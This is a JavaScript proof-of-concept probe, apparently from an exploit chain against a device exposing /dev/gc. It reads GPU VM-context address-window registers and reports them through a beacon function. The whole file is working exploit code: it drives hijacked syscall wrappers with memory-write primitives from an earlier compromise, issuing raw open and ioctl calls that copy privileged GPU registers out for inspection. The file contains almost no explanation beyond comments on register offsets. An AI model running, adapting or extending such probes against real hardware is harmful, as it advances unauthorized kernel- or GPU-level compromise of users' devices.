// probe567 — read the vmid0/vmid1 VA-window start and end registers (no submit).
//
// probe566 showed all four VM_CONTEXT*_CNTL are enabled with the same
// 0x1fffe07.  probe564/565 cloned only the vmid1 PT base (0x28ed) and the
// window END (0x292d), never the window START (0x290d/0x290e).  If vmid1's
// reset start is not 0, the IB VA 0xf800145000 is outside its window and the
// fetch faults regardless of the PT clone.
//
// Pairs: start lo/hi 0x290b/0x290c (vmid0), 0x290d/0x290e (vmid1)
//        end   lo/hi 0x292b/0x292c (vmid0), 0x292d/0x292e (vmid1)
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
const REGS = [0x290b, 0x290c, 0x290d, 0x290e, 0x292b, 0x292c, 0x292d, 0x292e];
globalThis.POC_ROUNDS = 18;

let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let vals = REGS.map(() => 0);

function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function copyrr(src, dst) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000); write32(F + 0x0c, 0x00000000);
  write32(F + 0x10, src); write32(F + 0x14, 0); write32(F + 0x18, dst);
  write32(F + 0x1c, 0);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.PROBE_OUTPUTS = [];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function oracle() { return Number((u64(ro) >> 8n) & 0xffffffffn) >>> 0; }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, ER];
  if (R >= 1 && R <= 16) {
    const idx = (R - 1) >> 1;
    if ((R & 1) === 1) {
      copyrr(REGS[idx], 0x226e);
      return [FR('fr' + idx), RD('rd' + idx), CL('cl' + idx), ER];
    }
    return [RD('cap' + idx), ER];
  }
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { fd = n(v[1]); return false; }
  if (R >= 2 && R <= 16 && (R & 1) === 0) {
    const i = (R - 2) >> 1;
    vals[i] = oracle() >>> 0;
    return false;
  }
  if (R === 17) {
    const h = (x) => '0x' + (x >>> 0).toString(16);
    const s0 = ((BigInt(vals[1]) << 32n) | BigInt(vals[0])) * 0x1000n;
    const s1 = ((BigInt(vals[3]) << 32n) | BigInt(vals[2])) * 0x1000n;
    const e0 = ((BigInt(vals[5]) << 32n) | BigInt(vals[4])) * 0x1000n;
    const e1 = ((BigInt(vals[7]) << 32n) | BigInt(vals[6])) * 0x1000n;
    beacon('VERDICT', `P567|s0=${s0.toString(16)}|e0=${e0.toString(16)}|s1=${s1.toString(16)}|e1=${e1.toString(16)}` +
      `|raw=${vals.map(h).join(',')}|ibin1=${0xf800145000n >= s1 && 0xf800145000n < e1 ? 1 : 0}`);
    flush_beacons();
    return true;
  }
  return false;
}
function poc_finish() {}
